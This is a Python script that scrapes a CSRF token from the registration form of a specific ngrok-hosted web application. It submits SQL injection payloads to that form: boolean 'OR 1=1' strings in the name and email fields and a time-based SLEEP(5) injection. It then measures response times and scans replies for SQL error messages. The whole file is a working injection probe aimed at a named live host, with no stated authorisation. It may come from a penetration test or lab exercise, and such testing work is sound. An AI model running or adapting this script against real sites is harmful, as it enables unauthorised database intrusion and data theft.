import requests
import re
import time

login_url = "https://unshedding-jamal-unjewelled.ngrok-free.dev/login"
register_url = "https://unshedding-jamal-unjewelled.ngrok-free.dev/register"

def test_register_sqli(name, email, password):
    session = requests.Session()
    try:
        response = session.get(register_url, timeout=10)
        token_match = re.search(r'name="_token" value="([^"]+)"', response.text)
        if not token_match:
            return None, 0
        token = token_match.group(1)
        
        data = {
            '_token': token,
            'name': name,
            'email': email,
            'password': password,
            'password_confirmation': password
        }
        
        start_time = time.time()
        response = session.post(register_url, data=data, allow_redirects=False, timeout=15)
        end_time = time.time()
        return response, end_time - start_time
    except Exception as e:
        print(f"Request failed: {e}")
        return None, 0

payloads = [
    {"name": "Test User", "email": "test@example.com", "password": "password123"}, # normal
    {"name": "Test User' OR 1=1 --", "email": "test2@example.com", "password": "password123"}, # boolean name
    {"name": "Test User", "email": "test3@example.com' OR 1=1 --", "password": "password123"}, # boolean email
    {"name": "Test User' AND (SELECT 1 FROM (SELECT(SLEEP(5)))a) --", "email": "test4@example.com", "password": "password123"}, # time-based name
]

for p in payloads:
    print(f"Testing name: {p['name']} | email: {p['email']}")
    resp, duration = test_register_sqli(p['name'], p['email'], p['password'])
    if resp is None:
        print("Failed to get CSRF token")
        continue
    print(f"Status: {resp.status_code}")
    print(f"Duration: {duration:.2f}s")
    if resp.status_code == 302:
        print(f"Redirected to: {resp.headers.get('Location')}")
    if resp.status_code == 200:
        if any(err in resp.text.lower() for err in ["sql syntax", "pdoexception", "query error"]):
            print("!!! POTENTIAL SQL ERROR DETECTED !!!")
    print("-" * 20)
